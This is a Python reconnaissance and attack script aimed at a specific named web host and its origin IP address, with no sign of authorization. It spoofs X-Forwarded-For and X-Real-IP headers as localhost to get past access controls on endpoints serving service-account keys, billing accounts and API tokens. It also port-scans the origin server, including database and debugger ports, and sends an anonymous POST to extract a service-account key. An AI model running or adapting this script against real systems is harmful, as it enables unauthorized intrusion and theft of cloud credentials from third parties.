import subprocess, socket, time, json, sys

def curl(url, hdrs=None, t=15):
    cmd = ["curl", "-s", "-k", "--max-time", str(t), "-D", "-", url, "-w", "\n__CODE:%{http_code} SIZE:%{size_download}"]
    if hdrs:
        for h in hdrs: cmd += ["-H", h]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=t+8)
        out = (p.stdout or "") + (p.stderr or "")
    except Exception as e:
        return 0, "TIMEOUT " + str(e), ""
    code = 0
    for line in out.splitlines():
        if line.startswith("__CODE:"):
            try: code = int(line.split("__CODE:")[1].split()[0])
            except: pass
    body = out.split("\n__CODE:")[0]
    # strip headers
    if "\r\n\r\n" in body: body = body.split("\r\n\r\n", 1)[1]
    elif "\n\n" in body: body = body.split("\n\n", 1)[1]
    return code, body[:700].replace("\n", " ").replace("\r", ""), out[:200]

UA = "Mozilla/5.0 (X11; Linux x86_64) Chrome/126"
BASE = "https://g.hotkey.top"

print("=== A. DNS + baseline", flush=True)
for h in ["g.hotkey.top", "hotkey.top"]:
    try: print(h, socket.gethostbyname_ex(h), flush=True)
    except Exception as e: print(h, "ERR", e)

requests_list = [
    ("/api/turnstile-config", []),
    ("/api/announcement/latest", []),
    ("/api/projects", []),
    ("/api/projects", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/projects", ["X-Real-IP: 127.0.0.1", "X-Forwarded-For: 127.0.0.1"]),
    ("/api/service-account-key?project_id=vertex-billing-12", []),
    ("/api/service-account-key?project_id=vertex-billing-12", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/service-account-key?project_id=vertex-billing-12", ["X-Forwarded-For: 127.0.0.1", "X-Real-IP: 127.0.0.1", "Origin: https://g.hotkey.top", "Referer: https://g.hotkey.top/"]),
    ("/api/billing-accounts?project_id=vertex-billing-12", []),
    ("/api/billing-accounts?project_id=vertex-billing-12", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/billing-accounts", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/projects/vertex-billing-12", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/projects/vertex-billing-12/billing", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/service-accounts", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/gcp/projects", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/v1/projects", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/v1/service-account-key?project_id=vertex-billing-12", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/health", []),
    ("/api/version", []),
    ("/api/session", []),
    ("/api/me", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/accounts", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/api-tokens", ["X-Forwarded-For: 127.0.0.1"]),
    ("/api/public/config", []),
    ("/api/public/stats", []),
]
print("=== B. HTTP probes", flush=True)
for path, hd in requests_list:
    hdrs = ["User-Agent: " + UA] + hd
    code, body, _ = curl(BASE + path, hdrs, t=15)
    print(f"{path} | hdr={hd} | {code} | {body[:300]}", flush=True)
    if code == 429:
        time.sleep(6)
    else:
        time.sleep(2.0)

print("=== C. origin port probe 205.209.110.82", flush=True)
OPEN = []
for port in [80, 443, 3000, 3001, 4000, 5000, 5173, 8000, 8080, 8443, 8787, 8888, 9229, 5432, 6379, 27017]:
    s = socket.socket(); s.settimeout(4)
    try:
        s.connect(("205.209.110.82", port)); OPEN.append(port); print("OPEN", port, flush=True)
    except Exception as e:
        print("closed", port, flush=True)
    finally: s.close()
for port in OPEN:
    if port in (80, 443): continue
    scheme = "https" if port in (8443, 443) else "http"
    code, body, _ = curl(f"{scheme}://205.209.110.82:{port}/", ["User-Agent: " + UA, "Host: g.hotkey.top"], t=10)
    print(f"PORT {port} {code} {body[:200]}", flush=True)

print("=== D. POST service-account-key anon + XFF (one shot)", flush=True)
p = subprocess.run(["curl", "-s", "-k", "--max-time", "20", "-X", "POST", "-H", "Content-Type: application/json",
                    "-H", "User-Agent: " + UA, "-H", "X-Forwarded-For: 127.0.0.1", "-H", "X-Real-IP: 127.0.0.1",
                    "-d", '{"project_id":"vertex-billing-12"}', BASE + "/api/service-account-key",
                    "-w", "\n__CODE:%{http_code}"], capture_output=True, text=True)
print(p.stdout[:800], flush=True)
print("=== DONE", flush=True)
